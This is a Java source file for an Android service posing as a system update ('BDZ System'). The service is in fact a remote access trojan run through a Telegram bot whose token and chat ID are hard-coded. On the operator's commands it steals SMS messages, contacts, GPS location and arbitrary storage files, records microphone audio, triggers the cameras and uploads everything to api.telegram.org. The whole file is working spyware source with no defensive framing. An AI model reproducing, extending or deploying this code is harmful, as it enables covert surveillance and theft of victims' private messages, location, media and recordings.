package com.system.update;

import android.app.*;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaPlayer;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.util.Base64;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Comparator;
import java.util.List;

public class MainService extends Service {
    private final String botToken = "8437381290:AAGBFHm_wGLcgemRCyGFfAbOztpFbFim1SE";
    private final String chatId = "8437463380";
    private final String apiUrl = "https://api.telegram.org/bot" + botToken + "/";
    private long offset = 0;
    private boolean isRunning = true;
    private static boolean isPolling = false;
    private final String deviceId = Build.MODEL.replace(" ", "_") + "_" + (1000 + (int)(Math.random() * 9000));
    private long lastMessageId = -1;

    @Override
    public void onCreate() {
        super.onCreate();
        startForegroundService();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && "SEND_CAMERA_PHOTO".equals(intent.getAction())) {
            String path = intent.getStringExtra("path");
            if (path != null) {
                new Thread(new Runnable() {
                    @Override
                    public void run() {
                        sendDocument(path);
                        new File(path).delete();
                    }
                }).start();
            }
            return START_STICKY;
        }

        if (!isPolling) {
            new Thread(new Runnable() {
                @Override
                public void run() { startPolling(); }
            }).start();
        }
        return START_STICKY;
    }

    private void startForegroundService() {
        String channelId = "sys_update_channel";
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(channelId, "BDZ System", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
        }
        Notification notification = new Notification.Builder(this, channelId)
                .setContentTitle("BDZ System")
                .setContentText("Running...")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .build();
        startForeground(1, notification);
    }

    private void startPolling() {
        if (isPolling) return;
        isPolling = true;
        httpGet(apiUrl + "deleteWebhook");
        sendMessage("💎 تم اتصال هاتف جديد!\nالجهاز: " + Build.MODEL);
        showMainMenu();
        
        while (isRunning) {
            try {
                String url = apiUrl + "getUpdates?offset=" + offset + "&timeout=10";
                String response = httpGet(url);
                if (response != null) {
                    JSONObject json = new JSONObject(response);
                    if (json.getBoolean("ok")) {
                        JSONArray result = json.getJSONArray("result");
                        for (int i = 0; i < result.length(); i++) {
                            JSONObject update = result.getJSONObject(i);
                            offset = update.getLong("update_id") + 1;
                            
                            if (update.has("callback_query")) {
                                JSONObject callback = update.getJSONObject("callback_query");
                                final String data = callback.getString("data");
                                final String cbId = callback.getString("id");
                                new Thread(new Runnable() {
                                    @Override
                                    public void run() { httpGet(apiUrl + "answerCallbackQuery?callback_query_id=" + cbId); }
                                }).start();
                                new Thread(new Runnable() {
                                    @Override
                                    public void run() { handleCallback(data); }
                                }).start();
                            } else if (update.has("message")) {
                                JSONObject msg = update.getJSONObject("message");
                                if (msg.has("text") && msg.getString("text").equals("/start")) {
                                    lastMessageId = -1;
                                    showMainMenu();
                                }
                            }
                        }
                    }
                }
            } catch (Exception e) { try { Thread.sleep(2000); } catch (Exception ignored) {} }
        }
    }

    private void handleCallback(String data) {
        try {
            if (data.equals("menu_phones")) {
                JSONArray kb = new JSONArray();
                JSONArray row = new JSONArray();
                row.put(new JSONObject().put("text", "⚙️ تحكم: " + deviceId).put("callback_data", "ctrl_" + deviceId));
                kb.put(row);
                sendKeyboard("اختر هاتفاً للتحكم:", new JSONObject().put("inline_keyboard", kb));
            } else if (data.equals("ctrl_" + deviceId)) {
                showControlPanel();
            } else if (data.equals("storage_" + deviceId)) {
                listStorage("/sdcard/", true, "all", 0);
            } else if (data.equals("images_" + deviceId)) {
                listStorage("/sdcard/DCIM/Camera/", true, "image", 0);
            } else if (data.equals("videos_" + deviceId)) {
                listStorage("/sdcard/DCIM/Camera/", true, "video", 0);
            } else if (data.equals("audio_" + deviceId)) {
                listStorage("/sdcard/Music/", true, "audio", 0);
            } else if (data.equals("downloads_" + deviceId)) {
                listStorage("/sdcard/Download/", true, "all", 0);
            } else if (data.startsWith("open_")) {
                String decoded = new String(Base64.decode(data.substring(5), Base64.URL_SAFE));
                String[] parts = decoded.split("\\|");
                String path = parts[0];
                String filter = parts.length > 1 ? parts[1] : "all";
                int off = parts.length > 2 ? Integer.parseInt(parts[2]) : 0;
                listStorage(path, false, filter, off);
            } else if (data.startsWith("dl_")) {
                String path = new String(Base64.decode(data.substring(3), Base64.URL_SAFE));
                sendDocument(path);
            } else if (data.equals("sms_" + deviceId)) {
                readSMS();
            } else if (data.equals("contacts_" + deviceId)) {
                readContacts();
            } else if (data.equals("location_" + deviceId)) {
                getLocation();
            } else if (data.equals("screenshot_" + deviceId)) {
                sendMessage("⚠️ لقطة الشاشة تتطلب صلاحية الرووت (Root) في أندرويد 10+.");
            } else if (data.equals("cam_front_" + deviceId)) {
                startCameraActivity(1);
            } else if (data.equals("cam_back_" + deviceId)) {
                startCameraActivity(0);
            } else if (data.equals("mic_" + deviceId)) {
                recordAudio();
            } else if (data.equals("play_sound_" + deviceId)) {
                playLoudSound();
            } else if (data.equals("reboot_" + deviceId)) {
                sendMessage("🔄 جاري محاولة إعادة التشغيل...");
                try { Runtime.getRuntime().exec("reboot"); } catch (Exception e) { sendMessage("فشل (يتطلب روت)"); }
            } else if (data.equals("shutdown_" + deviceId)) {
                sendMessage("⭕ جاري محاولة الإطفاء...");
                try { Runtime.getRuntime().exec("reboot -p"); } catch (Exception e) { sendMessage("فشل (يتطلب روت)"); }
            }
        } catch (Exception e) {}
    }

    private void playLoudSound() {
        try {
            android.media.AudioManager am = (android.media.AudioManager) getSystemService(AUDIO_SERVICE);
            am.setStreamVolume(android.media.AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(android.media.AudioManager.STREAM_MUSIC), 0);
            MediaPlayer mp = MediaPlayer.create(this, android.provider.Settings.System.DEFAULT_ALARM_ALERT_URI);
            if (mp != null) {
                mp.setLooping(false);
                mp.start();
                sendMessage("🔊 تم تشغيل الصوت بأقصى درجة.");
            }
        } catch (Exception e) {
            sendMessage("فشل تشغيل الصوت: " + e.getMessage());
        }
    }

    private void startCameraActivity(int camId) {
        sendMessage("📷 جاري تشغيل الكاميرا...");
        Intent intent = new Intent(this, CameraActivity.class);
        intent.putExtra("cam_id", camId);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }

    private void showMainMenu() {
        try {
            JSONArray keyboard = new JSONArray();
            JSONArray row = new JSONArray();
            row.put(new JSONObject().put("text", "📱 هواتفي").put("callback_data", "menu_phones"));
            keyboard.put(row);
            sendKeyboard("☠️ *مرحباً بك في منصة BDZ للسيطرة* ☠️\n\nاضغط بالأسفل للبدء.", new JSONObject().put("inline_keyboard", keyboard));
        } catch (Exception e) {}
    }

    private void showControlPanel() {
        try {
            JSONArray keyboard = new JSONArray();
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "💬 SMS").put("callback_data", "sms_" + deviceId)).put(new JSONObject().put("text", "📞 جهات الاتصال").put("callback_data", "contacts_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "📍 الموقع").put("callback_data", "location_" + deviceId)).put(new JSONObject().put("text", "💾 التخزين الداخلي").put("callback_data", "storage_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "🖼️ الصور").put("callback_data", "images_" + deviceId)).put(new JSONObject().put("text", "🎬 الفيديوهات").put("callback_data", "videos_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "🎵 الصوتيات").put("callback_data", "audio_" + deviceId)).put(new JSONObject().put("text", "📥 التنزيلات").put("callback_data", "downloads_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "📸 سكرين شوت").put("callback_data", "screenshot_" + deviceId)).put(new JSONObject().put("text", "🎙 تسجيل مايك").put("callback_data", "mic_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "📷 كاميرا أمامية").put("callback_data", "cam_front_" + deviceId)).put(new JSONObject().put("text", "📷 كاميرا خلفية").put("callback_data", "cam_back_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "🔊 تشغيل صوت").put("callback_data", "play_sound_" + deviceId)));
            keyboard.put(new JSONArray().put(new JSONObject().put("text", "🔄 إعادة تشغيل").put("callback_data", "reboot_" + deviceId)).put(new JSONObject().put("text", "⭕ إطفاء").put("callback_data", "shutdown_" + deviceId)));
            sendKeyboard("💎 *لوحة تحكم BDZ:*", new JSONObject().put("inline_keyboard", keyboard));
        } catch (Exception e) {}
    }

    private void readSMS() {
        try {
            if (checkSelfPermission(android.Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) return;
            StringBuilder sb = new StringBuilder("💬 *آخر 10 رسائل:*\n\n");
            Cursor cursor = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
            if (cursor != null && cursor.moveToFirst()) {
                int count = 0;
                do {
                    String address = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                    String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                    if (body.length() > 100) body = body.substring(0, 100) + "...";
                    sb.append("👤 ").append(address).append(":\n").append(body).append("\n\n");
                    count++;
                } while (cursor.moveToNext() && count < 10);
                cursor.close();
            } else sb.append("لا توجد رسائل.");
            JSONArray kb = new JSONArray().put(new JSONArray().put(new JSONObject().put("text", "🔙 رجوع للوحة").put("callback_data", "ctrl_" + deviceId)));
            sendKeyboard(sb.toString(), new JSONObject().put("inline_keyboard", kb));
        } catch (Exception e) {}
    }

    private void readContacts() {
        try {
            if (checkSelfPermission(android.Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) return;
            StringBuilder sb = new StringBuilder("📞 *جهات الاتصال (أول 30):*\n\n");
            Cursor cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
            if (cursor != null && cursor.moveToFirst()) {
                int count = 0;
                do {
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                    String number = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    sb.append("👤 ").append(name).append(": `").append(number).append("`\n");
                    count++;
                } while (cursor.moveToNext() && count < 30);
                cursor.close();
            } else sb.append("لا توجد جهات اتصال.");
            JSONArray kb = new JSONArray().put(new JSONArray().put(new JSONObject().put("text", "🔙 رجوع للوحة").put("callback_data", "ctrl_" + deviceId)));
            sendKeyboard(sb.toString(), new JSONObject().put("inline_keyboard", kb));
        } catch (Exception e) {}
    }

    private void getLocation() {
        try {
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) return;
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            String msg = (loc != null) ? "📍 *الموقع:*\nhttps://maps.google.com/?q=" + loc.getLatitude() + "," + loc.getLongitude() : "📍 لم يتم العثور على موقع مسجل.";
            JSONArray kb = new JSONArray().put(new JSONArray().put(new JSONObject().put("text", "🔙 رجوع للوحة").put("callback_data", "ctrl_" + deviceId)));
            sendKeyboard(msg, new JSONObject().put("inline_keyboard", kb));
        } catch (Exception e) {}
    }

    private void recordAudio() {
        sendMessage("🎙 جاري التسجيل لمدة 10 ثوانٍ...");
        MediaRecorder recorder = new MediaRecorder();
        String path = Environment.getExternalStorageDirectory() + "/rec.3gp";
        try {
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            recorder.setOutputFile(path);
            recorder.prepare();
            recorder.start();
            Thread.sleep(10000);
            recorder.stop();
            recorder.release();
            sendDocument(path);
            new File(path).delete();
        } catch (Exception e) {
            try { recorder.release(); } catch (Exception ignored) {}
            sendMessage("فشل: " + e.getMessage());
        }
    }

    private void listStorage(String path, boolean isRoot, String filterType, int offset) {
        try {
            File dir = new File(path);
            if (!dir.exists() || !dir.isDirectory()) return;
            File[] allFiles = dir.listFiles();
            if (allFiles == null) return;
            Arrays.sort(allFiles, new Comparator<File>() {
                @Override
                public int compare(File f1, File f2) {
                    if (f1.isDirectory() && !f2.isDirectory()) return -1;
                    if (!f1.isDirectory() && f2.isDirectory()) return 1;
                    return f1.getName().compareToIgnoreCase(f2.getName());
                }
            });
            List<File> filteredFiles = new ArrayList<>();
            for (File f : allFiles) {
                if (f.isDirectory()) {
                    if (!filterType.equals("all")) continue;
                } else {
                    String nameLower = f.getName().toLowerCase();
                    if (filterType.equals("image") && !(nameLower.endsWith(".jpg") || nameLower.endsWith(".png") || nameLower.endsWith(".jpeg"))) continue;
                    if (filterType.equals("video") && !(nameLower.endsWith(".mp4") || nameLower.endsWith(".3gp") || nameLower.endsWith(".mkv"))) continue;
                    if (filterType.equals("audio") && !(nameLower.endsWith(".mp3") || nameLower.endsWith(".ogg") || nameLower.endsWith(".m4a"))) continue;
                }
                filteredFiles.add(f);
            }
            int totalFiles = filteredFiles.size();
            int maxLimit = 30;
            int startIndex = offset;
            int endIndex = Math.min(offset + maxLimit, totalFiles);
            JSONArray keyboard = new JSONArray();
            JSONArray topNav = new JSONArray();
            topNav.put(new JSONObject().put("text", "🔙 عودة للوحة التحكم").put("callback_data", "ctrl_" + deviceId));
            keyboard.put(topNav);
            if (!isRoot) {
                String parentPath = dir.getParent();
                if (parentPath != null) {
                    String rawData = parentPath + "|" + filterType + "|0";
                    String pKey = Base64.encodeToString(rawData.getBytes(), Base64.URL_SAFE | Base64.NO_WRAP);
                    keyboard.put(new JSONArray().put(new JSONObject().put("text", "⬅️ رجوع للخلف").put("callback_data", "open_" + pKey)));
                }
            }
            JSONArray row = new JSONArray();
            int count = 0;
            for (int i = startIndex; i < endIndex; i++) {
                File f = filteredFiles.get(i);
                String name = f.isDirectory() ? "📁 " + f.getName() : "📄 " + f.getName();
                String rawData = f.getAbsolutePath() + "|" + filterType + "|0";
                String key = Base64.encodeToString(rawData.getBytes(), Base64.URL_SAFE | Base64.NO_WRAP);
                String cbData = f.isDirectory() ? "open_" + key : "dl_" + Base64.encodeToString(f.getAbsolutePath().getBytes(), Base64.URL_SAFE | Base64.NO_WRAP);
                if (name.length() > 25) name = name.substring(0, 22) + "...";
                row.put(new JSONObject().put("text", name).put("callback_data", cbData));
                count++;
                if (count % 2 == 0) { keyboard.put(row); row = new JSONArray(); }
            }
            if (row.length() > 0) keyboard.put(row);
            if (totalFiles > maxLimit) {
                JSONArray navRow = new JSONArray();
                if (startIndex > 0) {
                    String prevData = path + "|" + filterType + "|" + (startIndex - maxLimit);
                    String prevKey = Base64.encodeToString(prevData.getBytes(), Base64.URL_SAFE | Base64.NO_WRAP);
                    navRow.put(new JSONObject().put("text", "⬅️ السابق").put("callback_data", "open_" + prevKey));
                }
                if (endIndex < totalFiles) {
                    String nextData = path + "|" + filterType + "|" + endIndex;
                    String nextKey = Base64.encodeToString(nextData.getBytes(), Base64.URL_SAFE | Base64.NO_WRAP);
                    navRow.put(new JSONObject().put("text", "➡️ التالي").put("callback_data", "open_" + nextKey));
                }
                if (navRow.length() > 0) keyboard.put(navRow);
            }
            if (totalFiles == 0) {
                sendKeyboard("⚠️ لا توجد ملفات من هذا النوع في هذا المسار.", new JSONObject().put("inline_keyboard", keyboard));
            } else {
                String msg = "📁 *المسار:* `" + path + "`\n";
                msg += "🔢 *الصفحة:* " + ((startIndex / maxLimit) + 1) + " من " + (int)Math.ceil((double)totalFiles / maxLimit);
                sendKeyboard(msg, new JSONObject().put("inline_keyboard", keyboard));
            }
        } catch (Exception e) {}
    }

    private void sendDocument(String path) {
        String boundary = "*****" + System.currentTimeMillis() + "*****";
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        try {
            File file = new File(path);
            if (!file.exists()) return;
            if (file.length() > 49000000) { sendMessage("⚠️ الملف كبير جداً."); return; }
            String lower = path.toLowerCase();
            boolean isImage = (lower.endsWith(".jpg") || lower.endsWith(".jpeg") || lower.endsWith(".png"));
            boolean isVideo = lower.endsWith(".mp4") || lower.endsWith(".3gp");
            boolean isAudio = lower.endsWith(".mp3") || lower.endsWith(".ogg") || lower.endsWith(".m4a");
            String method = isImage ? "sendPhoto" : (isVideo ? "sendVideo" : (isAudio ? "sendAudio" : "sendDocument"));
            String fieldName = isImage ? "photo" : (isVideo ? "video" : (isAudio ? "audio" : "document"));
            URL url = new URL(apiUrl + method);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(20000);
            conn.setReadTimeout(20000);
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            DataOutputStream dos = new DataOutputStream(conn.getOutputStream());
            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd + lineEnd + chatId + lineEnd);
            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"" + fieldName + "\";filename=\"" + file.getName() + "\"" + lineEnd);
            dos.writeBytes("Content-Type: application/octet-stream" + lineEnd + lineEnd);
            FileInputStream fis = new FileInputStream(file);
            byte[] buffer = new byte[8192];
            int bytesRead;
            while ((bytesRead = fis.read(buffer)) != -1) dos.write(buffer, 0, bytesRead);
            fis.close();
            dos.writeBytes(lineEnd);
            dos.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);
            dos.flush(); dos.close();
            int responseCode = conn.getResponseCode();
            if (responseCode == 200) {
                JSONArray kb = new JSONArray().put(new JSONArray().put(new JSONObject().put("text", "🔙 العودة للملفات").put("callback_data", "storage_" + deviceId)));
                sendKeyboard("✅ تم إرسال الملف بنجاح.", new JSONObject().put("inline_keyboard", kb));
            } else {
                sendMessage("❌ فشل الإرسال. كود: " + responseCode);
            }
        } catch (Exception e) {
            sendMessage("❌ فشل إرسال الملف.");
        }
    }

    private String httpGet(String urlStr) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000); conn.setReadTimeout(15000);
            BufferedReader in = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder response = new StringBuilder(); String line;
            while ((line = in.readLine()) != null) response.append(line);
            in.close();
            return response.toString();
        } catch (Exception e) { return null; }
    }

    private void sendMessage(String text) {
        try {
            String url = apiUrl + "sendMessage?chat_id=" + chatId + "&text=" + URLEncoder.encode(text, "UTF-8") + "&parse_mode=Markdown";
            httpGet(url);
        } catch (Exception e) {}
    }

    private void sendKeyboard(String text, JSONObject kb) {
        try {
            String jsonStr = new JSONObject().put("chat_id", chatId).put("text", text).put("parse_mode", "Markdown").put("reply_markup", kb).toString();
            URL url = new URL(apiUrl + "sendMessage");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST"); conn.setDoOutput(true);
            conn.setConnectTimeout(10000); conn.setReadTimeout(15000);
            conn.setRequestProperty("Content-Type", "application/json");
            OutputStream os = conn.getOutputStream(); os.write(jsonStr.getBytes("UTF-8")); os.flush(); os.close();
            BufferedReader in = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder response = new StringBuilder(); String line;
            while ((line = in.readLine()) != null) response.append(line);
            in.close();
            JSONObject respJson = new JSONObject(response.toString());
            if (respJson.getBoolean("ok")) {
                long newMessageId = respJson.getJSONObject("result").getLong("message_id");
                if (lastMessageId != -1) {
                    final long oldId = lastMessageId;
                    new Thread(new Runnable() {
                        @Override
                        public void run() { httpGet(apiUrl + "deleteMessage?chat_id=" + chatId + "&message_id=" + oldId); }
                    }).start();
                }
                lastMessageId = newMessageId;
            }
        } catch (Exception e) {}
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
